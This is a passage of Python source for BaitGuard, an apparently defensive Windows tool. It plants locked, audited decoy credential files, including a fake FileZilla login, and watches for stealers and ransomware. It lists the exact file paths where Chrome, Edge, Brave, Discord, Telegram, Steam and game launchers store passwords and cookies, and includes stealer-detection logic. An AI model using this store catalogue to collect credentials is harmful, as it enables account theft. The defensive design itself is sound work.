        (os.path.join(appdata, "FileZilla", "sitemanager.xml"), os.path.join(appdata, "FileZilla"),
         b'<?xml version="1.0"?><FileZilla3><Servers><Server><Host>ftp.mustermann-webspace.de</Host>'
         b'<User>admin</User><Pass encoding="base64">U29tbWVyMjAyNCE=</Pass></Server></Servers></FileZilla3>'),
    ]
    # OneDrive would sync (= read) the file and get frozen doing so.
    if desktop and "onedrive" not in desktop.lower():
        specs[:0] = [(os.path.join(desktop, BAIT_KINDS[k][0]), None, BAIT_KINDS[k][1]())
                     for k in ("passwords", "codes", "seed")]
    # Ransomware baits: "!" sorts before all letters -> an encryptor usually hits them first.
    # No images/PDFs: Explorer reads their content for thumbnails and would trigger an alarm.
    if documents and "onedrive" not in documents.lower():
        specs += [(os.path.join(documents, BAIT_KINDS[k][0]), None, BAIT_KINDS[k][1]()) for k in ("bank", "keepass")]
    return specs


def clickfix_match(image, parent, cmdline):
    """Script program started by Explorer/Run dialog with a download or obfuscation command?"""
    return (os.path.basename((parent or "").lower()) == "explorer.exe"
            and os.path.basename((image or "").lower()) in CLICKFIX_HOSTS
            and CLICKFIX_RE.search(cmdline or "") is not None)


def ps_stealer_match(text):
    """PowerShell script attacks password/cookie stores AND sends something to the internet?"""
    t = (text or "").lower()
    return any(m in t for m in PS_CRED) and any(m in t for m in PS_EXFIL)


def store_hit(obj, stores):
    """Path from the event -> name of the real password store or None. stores: [(path_lower, name)]"""
    o = (obj or "").lower()
    return next((name for p, name in stores if o == p or o.startswith(p + "\\")), None)


def full_scan_due(last, now, days=30):
    """Last Defender full scan never or more than `days` days ago?"""
    return last is None or now - last > datetime.timedelta(days=days)


def slot_entries(val):
    """Userinit/Shell (comma list) or LSA packages (multi-string) -> single targets; LSA without extension -> .dll."""
    parts = val if isinstance(val, list) else str(val).split(",")
    out = []
    for p in parts:
        p = p.strip().strip('"').strip()
        if p:
            out.append(p + ".dll" if isinstance(val, list) and not os.path.splitext(p)[1] else p)
    return out


def to_open_path(object_name):
    """Path from the event -> openable path (shadow copies come as \\Device\\...)."""
    if object_name.startswith("\\Device\\"):
        return "\\\\?\\GLOBALROOT" + object_name
    return object_name


# ---------------------------------------------------------------- Windows part

def is_admin():
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        return False


def load_state():
    try:
        with open(STATE, encoding="utf-8") as f:
            return json.load(f)
    except (OSError, ValueError):
        return []


def save_state(state):
    save_json(STATE, state)


def secure_data_dir():
    """Data folder: only admins/SYSTEM may write, users only read. Take over old data.
    Take ownership first, then reset permissions: this also works if folders or files
    have broken permissions (earlier bug: 'Permission denied' on baits.json)."""
    import win32security, ntsecuritycon as con
    enable_security_privilege()
    os.makedirs(APP_DIR, exist_ok=True)
    _, admins, system = _sids()

    def reset(path, is_dir):
        flags = (con.OBJECT_INHERIT_ACE | con.CONTAINER_INHERIT_ACE) if is_dir else 0
        dacl = win32security.ACL()
        # Users get NO read right: otherwise a thief reads baits.json and avoids the baits on purpose.
        for sid, mask in ((admins, con.FILE_ALL_ACCESS), (system, con.FILE_ALL_ACCESS)):
            dacl.AddAccessAllowedAceEx(win32security.ACL_REVISION_DS, flags, mask, sid)
        # 1. owner (TakeOwnership right is enough), 2. permissions (the owner may always change them)
        win32security.SetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT,
                                           win32security.OWNER_SECURITY_INFORMATION, admins, None, None, None)
        win32security.SetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT,
                                           win32security.DACL_SECURITY_INFORMATION
                                           | win32security.PROTECTED_DACL_SECURITY_INFORMATION,
                                           None, None, dacl, None)

    # If a non-admin created the folder before the first start, they could have poisoned permissions/allowlist/baits.
    # If it is not owned by Administrators, discard the content instead of taking it over.
    try:
        owner = win32security.GetNamedSecurityInfo(
            APP_DIR, win32security.SE_FILE_OBJECT,
            win32security.OWNER_SECURITY_INFORMATION).GetSecurityDescriptorOwner()
    except Exception:
        owner = None
    if owner is not None and owner not in (admins, system):
        log("Datenordner gehoerte nicht Administratoren - Inhalt wird verworfen (moegliche Vorab-Manipulation)")
        for name in os.listdir(APP_DIR):
            q = os.path.join(APP_DIR, name)
            try:
                win32security.SetNamedSecurityInfo(q, win32security.SE_FILE_OBJECT,
                                                   win32security.OWNER_SECURITY_INFORMATION, admins, None, None, None)
                shutil.rmtree(q) if os.path.isdir(q) and not is_reparse(q) else os.remove(q)
            except OSError:
                pass
    reset(APP_DIR, True)
    for name in os.listdir(APP_DIR):
        reset(os.path.join(APP_DIR, name), os.path.isdir(os.path.join(APP_DIR, name)))
    # Old data folder in the user profile: do not take over (everyone writes there), only delete.
    shutil.rmtree(OLD_APP_DIR, ignore_errors=True)


def install_program():
    """If the .exe does not yet run from Program Files: copy it there (only admins may write there)."""
    if not getattr(sys, "frozen", False):
        return
    src = os.path.dirname(sys.executable)
    if os.path.normcase(src) != os.path.normcase(PROGRAM_DIR):
        shutil.copytree(src, PROGRAM_DIR, dirs_exist_ok=True)


def task_exists():
    return subprocess.run([sysexe("schtasks.exe"), "/query", "/tn", "BaitGuard"], capture_output=True,
                          creationflags=subprocess.CREATE_NO_WINDOW).returncode == 0


def set_audit(enable):
    # Success AND failure: the baits are locked, so attacks arrive as "denied"
    state = "enable" if enable else "disable"
    OWN_AUDIT_CHANGES.append(datetime.datetime.now(datetime.timezone.utc))
    del OWN_AUDIT_CHANGES[:-20]
    subprocess.run([sysexe("auditpol.exe"), "/set", f"/subcategory:{FILE_SYSTEM_AUDIT}", f"/success:{state}",
                    f"/failure:{state}"],
                   check=True, capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)
    # "Handle Manipulation: Failure" - so that denied accesses (4656) are logged reliably
    subprocess.run([sysexe("auditpol.exe"), "/set", "/subcategory:{0CCE9223-69AE-11D9-BED3-505054503030}",
                    f"/failure:{state}"],
                   check=True, capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)


def running_in_app_package():
    """Started from a Store/MSIX app (e.g. the Claude app)? Then Windows redirects AppData
    into the app folder: baits end up in the wrong place and Sysmon & co. fail.
    GetCurrentPackageFullName does not always detect this, so test directly: create a probe folder
    and see whether it shows up in a Packages\\...\\LocalCache."""
    import glob
    name = "baitguard_probe_" + os.urandom(4).hex()
    probe = os.path.join(os.environ["APPDATA"], name)
    try:
        os.makedirs(probe)
    except OSError:
        return False
    try:
        pattern = os.path.join(os.environ["LOCALAPPDATA"], "Packages", "*", "LocalCache", "Roaming", name)
        return bool(glob.glob(pattern))
    finally:
        os.rmdir(probe)


class _AuditPolicy(ctypes.Structure):
    _fields_ = [("sub", _GUID), ("info", ctypes.c_ulong), ("cat", _GUID)]


def audit_enabled():
    """Is 'File System: Success and Failure' still active? Unclear -> True (no false alarm)."""
    guid = _GUID(0x0CCE921D, 0x69AE, 0x11D9, (ctypes.c_ubyte * 8)(0xBE, 0xD3, 0x50, 0x50, 0x54, 0x50, 0x30, 0x30))
    pol = ctypes.POINTER(_AuditPolicy)()
    adv = ctypes.windll.advapi32
    if not adv.AuditQuerySystemPolicy(ctypes.byref(guid), 1, ctypes.byref(pol)):
        return True
    try:
        return pol[0].info & 3 == 3
    finally:
        adv.AuditFree(pol)


def enable_security_privilege():
    """Set SACL (Security), set owner and release locked files again (Restore/TakeOwnership)."""
    import win32api, win32security, ntsecuritycon as con
    tok = win32security.OpenProcessToken(win32api.GetCurrentProcess(),
                                         con.TOKEN_ADJUST_PRIVILEGES | con.TOKEN_QUERY)
    privs = [(win32security.LookupPrivilegeValue(None, n), con.SE_PRIVILEGE_ENABLED)
             for n in (win32security.SE_SECURITY_NAME, win32security.SE_RESTORE_NAME,
                       win32security.SE_TAKE_OWNERSHIP_NAME)]
    win32security.AdjustTokenPrivileges(tok, False, privs)


def _sids():
    import win32security
    return [win32security.CreateWellKnownSid(k) for k in
            (win32security.WinWorldSid, win32security.WinBuiltinAdministratorsSid, win32security.WinLocalSystemSid)]


def deny_mask(is_dir):
    # File: nobody may read/write/delete -> even with 1 s delay nothing gets stolen.
    # Folder: nobody may delete/move it or anything in it.
    return (DELETE | DELETE_CHILD) if is_dir else (READ_DATA | WRITE_DATA | APPEND_DATA | DELETE)


def protect(path, is_dir):
    """Locks the bait and sets auditing (SACL) for success and failure.
    Owner = Administrators: malware without admin rights cannot lift the lock again."""
    import win32security, ntsecuritycon as con
    everyone, admins, system = _sids()
    dacl = win32security.ACL()
    dacl.AddAccessDeniedAce(win32security.ACL_REVISION, deny_mask(is_dir), everyone)
    dacl.AddAccessAllowedAce(win32security.ACL_REVISION, con.FILE_ALL_ACCESS, admins)
    dacl.AddAccessAllowedAce(win32security.ACL_REVISION, con.FILE_ALL_ACCESS, system)
    look = con.FILE_READ_ATTRIBUTES | con.FILE_READ_EA | con.READ_CONTROL | con.SYNCHRONIZE
    if is_dir:
        look |= con.FILE_LIST_DIRECTORY | con.FILE_TRAVERSE
    dacl.AddAccessAllowedAce(win32security.ACL_REVISION, look, everyone)  # file stays visible
    sacl = win32security.ACL()
    sacl.AddAuditAccessAce(win32security.ACL_REVISION, DIR_AUDIT if is_dir else FILE_AUDIT, everyone, True, True)
    info = (win32security.OWNER_SECURITY_INFORMATION | win32security.DACL_SECURITY_INFORMATION
            | win32security.PROTECTED_DACL_SECURITY_INFORMATION | win32security.SACL_SECURITY_INFORMATION)
    win32security.SetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT, info, admins, None, dacl, sacl)


def is_protected(path, is_dir):
    """Are lock and auditing still there? (Only an admin could have removed them.)"""
    import win32security
    everyone = _sids()[0]
    sd = win32security.GetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT,
                                            win32security.DACL_SECURITY_INFORMATION
                                            | win32security.SACL_SECURITY_INFORMATION)
    sacl, dacl = sd.GetSecurityDescriptorSacl(), sd.GetSecurityDescriptorDacl()
    if sacl is None or sacl.GetAceCount() == 0 or dacl is None:
        return False
    need = deny_mask(is_dir)
    for i in range(dacl.GetAceCount()):
        (ace_type, _flags), mask, sid = dacl.GetAce(i)
        if ace_type == win32security.ACCESS_DENIED_ACE_TYPE and sid == everyone and (mask & need) == need:
            return True
    return False


def unlock(path):
    """Lift the lock (only for 'Remove baits')."""
    import win32security, ntsecuritycon as con
    _, admins, _ = _sids()
    dacl = win32security.ACL()
    dacl.AddAccessAllowedAce(win32security.ACL_REVISION, con.FILE_ALL_ACCESS, admins)
    win32security.SetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT,
                                       win32security.OWNER_SECURITY_INFORMATION
                                       | win32security.DACL_SECURITY_INFORMATION
                                       | win32security.PROTECTED_DACL_SECURITY_INFORMATION,
                                       admins, None, dacl, None)


def _store_ace(sacl):
    """Index of our read audit entry (Everyone, READ_DATA, not inherited) in the SACL, else None."""
    import win32security
    everyone = _sids()[0]
    for i in range(sacl.GetAceCount() if sacl else 0):
        (ace_type, flags), mask, sid = sacl.GetAce(i)
        if (ace_type == win32security.SYSTEM_AUDIT_ACE_TYPE and sid == everyone and mask == READ_DATA
                and not flags & 0x10):  # INHERITED_ACE (missing in ntsecuritycon)
            return i
    return None


def audit_store(path, is_dir):
    """Real store: ONLY log who reads (SACL). Never lock - browsers/Discord must keep reading it."""
    import win32security, ntsecuritycon as con
    sd = win32security.GetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT, win32security.SACL_SECURITY_INFORMATION)
    sacl = sd.GetSecurityDescriptorSacl()
    if _store_ace(sacl) is not None:
        return  # set only when needed: every set creates event 4907
    sacl = sacl or win32security.ACL()
    # Folder: only for the files in it (listing the folder itself would be READ_DATA = event flood)
    flags = (con.OBJECT_INHERIT_ACE | con.INHERIT_ONLY_ACE) if is_dir else 0
    sacl.AddAuditAccessAceEx(win32security.ACL_REVISION_DS, flags, READ_DATA, _sids()[0], True, False)
    win32security.SetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT, win32security.SACL_SECURITY_INFORMATION,
                                       None, None, None, sacl)


def unaudit_store(path):
    import win32security
    sd = win32security.GetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT, win32security.SACL_SECURITY_INFORMATION)
    sacl = sd.GetSecurityDescriptorSacl()
    i = _store_ace(sacl)
    if i is not None:
        sacl.DeleteAce(i)
        win32security.SetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT,
                                           win32security.SACL_SECURITY_INFORMATION, None, None, None, sacl)


def real_stores(appdata, local, baits, progs):
    """Password/cookie stores of actually installed programs: [(path, folder?, name)], without bait paths.
    baits: lowercase bait paths and roots, progs: Program Files folders."""
    import glob

    def installed(rel):
        return any(os.path.isfile(os.path.join(d, rel)) for d in list(progs) + [local])

    out = []
    for name, data, exe in (("Chrome", ("Google", "Chrome"), "Google\\Chrome\\Application\\chrome.exe"),
                            ("Edge", ("Microsoft", "Edge"), "Microsoft\\Edge\\Application\\msedge.exe"),
                            ("Brave", ("BraveSoftware", "Brave-Browser"), "BraveSoftware\\Brave-Browser\\Application\\brave.exe")):
        if not installed(exe):
            continue
        data = os.path.join(local, *data, "User Data")
        out.append((os.path.join(data, "Local State"), False, name))
        try:
            profiles = [p for p in os.listdir(data) if p == "Default" or p.startswith("Profile ")]
        except OSError:
            profiles = []
        out += [(os.path.join(data, p, f), False, name) for p in profiles
                for f in ("Login Data", "Web Data", "Network\\Cookies")]
    if os.path.isfile(os.path.join(local, "Discord", "Update.exe")):
        out.append((os.path.join(appdata, "discord", "Local Storage", "leveldb"), True, "Discord"))
    if os.path.isfile(os.path.join(appdata, "Telegram Desktop", "Telegram.exe")):
        out.append((os.path.join(appdata, "Telegram Desktop", "tdata"), True, "Telegram"))
    out.append((os.path.join(local, "Roblox", "LocalStorage", "RobloxCookies.dat"), False, "Roblox"))
    mc = os.path.join(appdata, ".minecraft")
    out += [(p, False, "Minecraft") for pat in ("launcher_accounts*.json", "launcher_msa_credentials*.bin")
            for p in glob.glob(os.path.join(glob.escape(mc), pat))]
    for d in progs:
        steam = os.path.join(d, "Steam")
        if os.path.isfile(os.path.join(steam, "steam.exe")):
            out += [(p, False, "Steam") for p in [os.path.join(steam, "config", "config.vdf")]
                    + glob.glob(os.path.join(glob.escape(steam), "ssfn*"))]

    def is_bait(p):
        p = p.lower()
        return any(p == b or p.startswith(b + "\\") or b.startswith(p + "\\") for b in baits)

    return [(p, d, n) for p, d, n in out if (os.path.isdir(p) if d else os.path.isfile(p)) and not is_bait(p)]


def audit_real_stores(watcher):
    """Set read auditing on real stores (add missing ones) and tell the watcher."""
    stores = real_stores(os.environ["APPDATA"], os.environ["LOCALAPPDATA"], watcher.paths, PROGRAM_DIRS)
    old = set(load_json(STORES, []))
    done = set(old)
    for path, is_dir, _ in stores:
        try:
            audit_store(path, is_dir)
            done.add(path)
        except Exception as e:
            if path not in STORE_ERRORS:  # not into the log every 15 s
                STORE_ERRORS.add(path)
                log(f"Ueberwachung fuer {path} nicht moeglich: {e!r}")
    if done != old:
        save_json(STORES, sorted(done))
    watcher.stores = [(p.lower(), name) for p, _, name in stores]


def bait_dirs(path, root):
    """All folders created by us between bait and root folder."""
    if not root:
        return []
    dirs, d = [], os.path.dirname(path)
    while len(d) > len(root) and os.path.normcase(d).startswith(os.path.normcase(root)):
        dirs.append(d)
        d = os.path.dirname(d)
    return dirs + [root]


def file_ident(path):
    """(file ID, size) - stays the same on move, hardlink and in shadow copies.
    Opens without read right, so it does not trigger an alarm itself."""
    import win32file
    try:
        h = win32file.CreateFile(to_open_path(path), 0, 7, None, win32file.OPEN_EXISTING,
                                 win32file.FILE_FLAG_BACKUP_SEMANTICS, None)
    except Exception:
        return None
    try:
        info = win32file.GetFileInformationByHandle(h)
    finally:
        h.Close()
    # info: attrs, ctime, atime, mtime, volserial, sizeHigh, sizeLow, links, idxHigh, idxLow
    return (info[8] << 32) | info[9], (info[5] << 32) | info[6]


def is_reparse(path):
    """Junction/symlink? Malware could replace a bait folder with a junction to C:\\Windows
    so that BaitGuard (with admin rights) creates files or changes permissions there."""
    attrs = ctypes.windll.kernel32.GetFileAttributesW(path) & 0xFFFFFFFF  # ctypes returns -1 instead of 0xFFFFFFFF
    return attrs != 0xFFFFFFFF and bool(attrs & 0x400)


def bait_chain(path, root):
    """All paths BaitGuard touches: root folder .. bait. Without root: file, folder and all
    folders above up to the user folder (a junction there could redirect to C:\\Windows)."""
    if root:
        return [path] + bait_dirs(path, root)
    chain, d = [path, os.path.dirname(path)], os.path.dirname(os.path.dirname(path))
    while in_profile(d):
        chain.append(d)
        d = os.path.dirname(d)
    return chain


def install_baits():
    """Places missing baits (again) and sets auditing. Idempotent, runs every 15 s.
    Returns: (state, list of (object, text, alarm?) that an attacker could have caused)."""
    from win32com.shell import shell, shellcon
    problems = []
    if not audit_enabled():  # set only when needed: every set creates event 4719
        problems.append(("Windows-Dateiueberwachung", "war ausgeschaltet - wieder eingeschaltet", True))
        set_audit(True)
    enable_security_privilege()
    desktop = shell.SHGetFolderPath(0, shellcon.CSIDL_DESKTOPDIRECTORY, None, 0)
    documents = shell.SHGetFolderPath(0, shellcon.CSIDL_PERSONAL, None, 0)
    specs = bait_specs(os.environ["APPDATA"], os.environ["LOCALAPPDATA"], desktop, documents)
    specs += [(c["path"], None, BAIT_KINDS[c["kind"]][1]()) for c in custom_baits()]
    contents = {p: c for p, _, c in specs}
    valid = {p: r for p, r, _ in specs}
    # only entries that belong to our baits (baits.json could have been tampered with earlier)
    state = [s for s in load_state() if s.get("path") in valid and s.get("root") == valid[s["path"]]]
    retired = set(load_json(RETIRED, []))
    known = {s["path"] for s in state}
    for path, root, _ in specs:
        # Never write into folders of real programs: only create if the folder does not exist yet.
        # Folder missing -> create it; it holds only our bait (list lost) -> take it over again
        orphan = root and os.path.isfile(path) and not real_app_moved_in(path, root)
        if path not in known and path not in retired and (not os.path.exists(root or path) or orphan):
            state.append({"path": path, "root": root, "ids": []})
    keep = []
    custom_paths = {c["path"] for c in custom_baits()}
    for s in state:
        try:
            _install_one(s, contents, keep, problems, retired, custom_paths)
        except Exception as e:
            if s not in keep:  # keep entry: the next run tries again
                keep.append(s)
            log(f"Koeder {s['path']} nicht ausgelegt: {e!r}")
    save_state(keep)
    return keep, problems


def _install_one(s, contents, keep, problems, retired, custom_paths):
    path, root, ids = s["path"], s.get("root"), s.setdefault("ids", [])
    if not root and path in custom_paths and not os.path.isdir(os.path.dirname(path)):
        # User renamed/deleted the folder: do not recreate it (no false alarm)
        save_json(CUSTOM, [c for c in custom_baits() if c["path"] != path])
        problems.append((path, "Ordner des eigenen Koeders gibt es nicht mehr - Koeder aus der Liste genommen", False))
        return
    if any(is_reparse(x) for x in bait_chain(path, root)):
        problems.append((path, "Koeder-Ordner wurde durch eine Verknuepfung (Junction) ersetzt - "
                               "Angriff? Koeder wird nicht mehr angefasst", True))
        return
    if root and real_app_moved_in(path, root):
        # real program (e.g. Discord) was installed: clean up the bait, otherwise we get in its way
        remove_bait(path, root)
        retired.add(path)
        save_json(RETIRED, sorted(retired))
        problems.append((root, "gehoert jetzt einem echten Programm - Koeder dort entfernt", False))
        return
    keep.append(s)
    if not os.path.exists(path):
        if ids:
            problems.append((path, "Koeder fehlte (verschoben/geloescht) - neu ausgelegt, "
                                   "das Original wird weiter an seiner Datei-ID erkannt", True))
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "wb") as f:
            f.write(contents.get(path) or os.urandom(2048))
        ctypes.windll.kernel32.SetFileAttributesW(path, 0x2000)  # NOT_CONTENT_INDEXED
    # set again only when needed: every set creates entries in the security log
    if not is_protected(path, False):
        if ids and os.path.exists(path):
            problems.append((path, "Sperre/Ueberwachung des Koeders war entfernt - wieder gesetzt", True))
        protect(path, False)
    for d in bait_dirs(path, root):
        if os.path.isdir(d) and not is_protected(d, True):
            protect(d, True)
    fid = file_ident(path)
    if fid and list(fid) not in ids:
        ids.append(list(fid))


def real_app_moved_in(path, root):
    """Does the root folder hold more than our bait chain? Then a real program has taken it over."""
    try:
        names = {n.lower() for n in os.listdir(root)}
    except OSError:
        return False
    ours = os.path.relpath(path, root).split(os.sep)[0].lower()
    return bool(names - {ours})


def remove_bait(path, root):
    """Delete only the bait file and then only EMPTY folders (never foreign data)."""
    if any(is_reparse(x) for x in bait_chain(path, root)):
        return
    for d in bait_dirs(path, root):
        if os.path.isdir(d):
            unlock(d)
    if os.path.exists(path):
        unlock(path)
        os.remove(path)
    for d in bait_dirs(path, root):  # from inside to outside
        try:
            os.rmdir(d)
        except OSError:
            pass  # not empty: belongs (also) to a real program


def load_json(path, default):
    try:
        with open(path, encoding="utf-8") as f:
            return json.load(f)
    except (OSError, ValueError):
        return default


WRITTEN = {}  # path -> content last written by BaitGuard itself (detects foreign changes)


def save_json(path, data):
    """Write to .tmp first, then replace: a power cut in the middle of writing leaves the old file intact."""
    os.makedirs(os.path.dirname(path), exist_ok=True)
    text = json.dumps(data, indent=1)
    with open(path + ".tmp", "w", encoding="utf-8") as f:
        f.write(text)
    os.replace(path + ".tmp", path)
    WRITTEN[path] = text


def check_foreign_edits(paths):
    """Settings/allow list may only be changed by BaitGuard. If an admin program changes them (e.g. protection off,
    "always allow" itself), the last own state is written back. Returns the affected names."""
    changed = []
    for path in paths:
        try:
            with open(path, encoding="utf-8") as f:
                now = f.read()
        except OSError:
            now = None
        if path not in WRITTEN:  # first run: the state at startup counts as genuine
            WRITTEN[path] = now
        elif now != WRITTEN[path]:
            if WRITTEN[path] is None:
                os.remove(path)
            else:
                with open(path + ".tmp", "w", encoding="utf-8") as f:
                    f.write(WRITTEN[path])
                os.replace(path + ".tmp", path)
            changed.append(os.path.basename(path))
    return changed


def ransom_hit(path, eid):
    """Looks like encryption? 26 = document deleted, 11 = new file "name.docx.xyz"."""
    p = (path or "").lower()
    if not any(d in p for d in USER_DIRS):
        return False
    name = os.path.basename(p)
    if eid == 26:
        return name.endswith(DOC_EXT)
    stem, ext = os.path.splitext(name)
    return eid == 11 and stem.endswith(DOC_EXT) and ext not in DOC_EXT + DOWNLOAD_EXT


def version_tuple(v):
    return tuple(int(x) for x in re.findall(r"\d+", v or "")[:3])


EN = [  # event texts for the English UI; MORE_TEXT below adds the rest
    ('wollte die Datei lesen – Windows hat es blockiert, nichts gestohlen', 'tried to read the file – Windows blocked it, nothing was stolen'),
    ('wollte die Datei ändern – Windows hat es blockiert, die Datei ist unverändert', 'tried to change the file – Windows blocked it, the file is unchanged'),
    ('wollte die Datei umbenennen, verschieben oder löschen – Windows hat es blockiert, die Datei ist unverändert', 'tried to rename, move or delete the file – Windows blocked it, the file is unchanged'),
    ('wollte die Zugriffsrechte der Datei ändern – Windows hat es blockiert', "tried to change the file's permissions – Windows blocked it"),
    ('hat die Datei umbenannt, verschoben oder gelöscht', 'renamed, moved or deleted the file'),
    ('hat die Zugriffsrechte der Datei geändert', "changed the file's permissions"),
    ('hat die Datei gelesen', 'read the file'),
    ('hat die Datei geändert', 'changed the file'),
    ('nachgemeldet (BaitGuard lief nicht)', 'reported late (BaitGuard was not running)'),
    ('nur gewarnt (verifizierte App)', 'warned only (verified app)'),
    ('nur gewarnt (Systemprozess)', 'warned only (system process)'),
    ('nur gewarnt (Einstellung)', 'warned only (setting)'),
    ('Explorer neu gestartet (Fremdcode entfernt)', 'Explorer restarted (injected code removed)'),
    ('Einfrieren fehlgeschlagen', 'freeze failed'),
    ('EINGEFROREN', 'FROZEN'),
    ('Internet gesperrt', 'internet blocked'),
    ('BEENDET', 'KILLED'),
    ('Manipulation', 'Tampering'),
    ('verschoben/umbenannt/geloescht', 'moved/renamed/deleted'),
    ('Rechte/Besitzer geaendert', 'permissions/owner changed'),
    ('veraendert/ueberschrieben', 'modified/overwritten'),
    ('BLOCKIERT, nichts gestohlen', 'BLOCKED, nothing stolen'),
    ('gelesen', 'read'),
    ('versucht BaitGuard zu beenden/anzuhalten/zu manipulieren', 'tries to kill/suspend/tamper with BaitGuard'),
    ('veraendert/loescht viele Dateien in kurzer Zeit', 'changes/deletes many files in a short time'),
    ('neu eingetragen (startet bei jedem PC-Start)', 'newly added (starts with every boot)'),
    ('fertig - nichts gefunden', 'done - nothing found'),
    ('laeuft (dauert einige Minuten) ...', 'running (takes a few minutes) ...'),
    ('harmlose Zugriffe geprueft', 'harmless accesses checked'),
    ('Treffer in 7 Tagen', 'hits in 7 days'),
    ('alles ruhig', 'all quiet'),
    ('Details im Protokoll', 'details in the log'),
    ('Wochenbericht', 'Weekly summary'),
    ('Zwischenablage', 'Clipboard'),
    ('Defender-Schnellscan', 'Defender quick scan'),
    ('Defender-Vollscan', 'Defender full scan'),
    ('in Quarantaene', 'quarantined'),
    ('Quarantaene', 'quarantine'),
]


# Common event texts in more languages (same order as EVENT_KEYS).
# The other event texts are in MORE_TEXT below; the self-test fails if a language misses one.
EVENT_KEYS = (
    "nachgemeldet (BaitGuard lief nicht)", "nur gewarnt (verifizierte App)", "nur gewarnt (Systemprozess)",
    "nur gewarnt (Einstellung)", "Explorer neu gestartet (Fremdcode entfernt)", "Einfrieren fehlgeschlagen",
    "EINGEFROREN", "Internet gesperrt", "BEENDET", "Manipulation", "verschoben/umbenannt/geloescht",
    "Rechte/Besitzer geaendert", "veraendert/ueberschrieben", "BLOCKIERT, nichts gestohlen", "gelesen",
    "versucht BaitGuard zu beenden/anzuhalten/zu manipulieren", "veraendert/loescht viele Dateien in kurzer Zeit",
    "neu eingetragen (startet bei jedem PC-Start)", "fertig - nichts gefunden", "laeuft (dauert einige Minuten) ...",
    "harmlose Zugriffe geprueft", "Treffer in 7 Tagen", "alles ruhig", "Details im Protokoll", "Wochenbericht",
    "Zwischenablage", "Defender-Schnellscan", "Defender-Vollscan", "in Quarantaene", "Quarantaene")
EVENT_TEXT = {lang: dict(zip(EVENT_KEYS, texts, strict=True)) for lang, texts in {
    "es": ("notificado tarde (BaitGuard no estaba activo)", "solo aviso (app verificada)", "solo aviso (proceso del sistema)",
           "solo aviso (ajuste)", "Explorer reiniciado (código ajeno eliminado)", "error al congelar",
           "CONGELADO", "Internet bloqueado", "FINALIZADO", "Manipulación", "movido/renombrado/eliminado",
           "permisos/propietario cambiados", "modificado/sobrescrito", "BLOQUEADO, nada robado", "leído",
           "intenta cerrar/pausar/manipular BaitGuard", "cambia/borra muchos archivos en poco tiempo",
           "añadido (se inicia con cada arranque)", "terminado - nada encontrado", "en curso (tarda unos minutos) ...",
           "accesos inofensivos revisados", "detecciones en 7 días", "todo tranquilo", "detalles en el registro", "Resumen semanal",
           "Portapapeles", "Análisis rápido de Defender", "Análisis completo de Defender", "en cuarentena", "cuarentena"),
    "fr": ("signalé en retard (BaitGuard ne tournait pas)", "simple avertissement (app vérifiée)",
           "simple avertissement (processus système)", "simple avertissement (réglage)",
           "Explorer redémarré (code étranger supprimé)", "échec du gel",
           "GELÉ", "Internet bloqué", "ARRÊTÉ", "Manipulation", "déplacé/renommé/supprimé",
           "droits/propriétaire modifiés", "modifié/écrasé", "BLOQUÉ, rien volé", "lu",
           "tente d'arrêter/suspendre/manipuler BaitGuard", "modifie/supprime beaucoup de fichiers en peu de temps",
           "nouvelle entrée (démarre à chaque démarrage du PC)", "terminé - rien trouvé", "en cours (quelques minutes) ...",
           "accès inoffensifs vérifiés", "alertes en 7 jours", "tout est calme", "détails dans le journal", "Résumé hebdomadaire",
           "Presse-papiers", "Analyse rapide Defender", "Analyse complète Defender", "en quarantaine", "quarantaine"),
    "it": ("segnalato in ritardo (BaitGuard non era attivo)", "solo avviso (app verificata)", "solo avviso (processo di sistema)",
           "solo avviso (impostazione)", "Explorer riavviato (codice estraneo rimosso)", "congelamento non riuscito",
           "CONGELATO", "Internet bloccato", "TERMINATO", "Manomissione", "spostato/rinominato/eliminato",
           "permessi/proprietario cambiati", "modificato/sovrascritto", "BLOCCATO, niente rubato", "letto",
           "tenta di chiudere/sospendere/manomettere BaitGuard", "modifica/elimina molti file in poco tempo",
           "nuova voce (parte a ogni avvio del PC)", "finito - niente trovato", "in corso (richiede qualche minuto) ...",
           "accessi innocui controllati", "rilevamenti in 7 giorni", "tutto tranquillo", "dettagli nel registro",
           "Riepilogo settimanale", "Appunti", "Scansione rapida Defender", "Scansione completa Defender",
           "in quarantena", "quarantena"),
    "nl": ("later gemeld (BaitGuard draaide niet)", "alleen gewaarschuwd (geverifieerde app)",
           "alleen gewaarschuwd (systeemproces)", "alleen gewaarschuwd (instelling)",
           "Verkenner opnieuw gestart (vreemde code verwijderd)", "bevriezen mislukt",
           "BEVROREN", "internet geblokkeerd", "BEËINDIGD", "Manipulatie", "verplaatst/hernoemd/verwijderd",
           "rechten/eigenaar gewijzigd", "gewijzigd/overschreven", "GEBLOKKEERD, niets gestolen", "gelezen",
           "probeert BaitGuard te beëindigen/pauzeren/manipuleren", "wijzigt/verwijdert veel bestanden in korte tijd",
           "nieuw toegevoegd (start bij elke pc-start)", "klaar - niets gevonden", "bezig (duurt een paar minuten) ...",
           "onschuldige toegangen gecontroleerd", "detecties in 7 dagen", "alles rustig", "details in het logboek",
           "Weekoverzicht", "Klembord", "Defender snelle scan", "Defender volledige scan", "in quarantaine", "quarantaine"),
    "pt": ("notificado depois (BaitGuard não estava rodando)", "apenas aviso (app verificado)", "apenas aviso (processo do sistema)",
           "apenas aviso (configuração)", "Explorer reiniciado (código estranho removido)", "falha ao congelar",
           "CONGELADO", "Internet bloqueada", "ENCERRADO", "Adulteração", "movido/renomeado/excluído",
           "permissões/proprietário alterados", "alterado/sobrescrito", "BLOQUEADO, nada roubado", "lido",
           "tenta encerrar/pausar/adulterar o BaitGuard", "altera/exclui muitos arquivos em pouco tempo",
           "nova entrada (inicia com o PC)", "concluído - nada encontrado", "em andamento (leva alguns minutos) ...",
           "acessos inofensivos verificados", "detecções em 7 dias", "tudo tranquilo", "detalhes no log", "Resumo semanal",
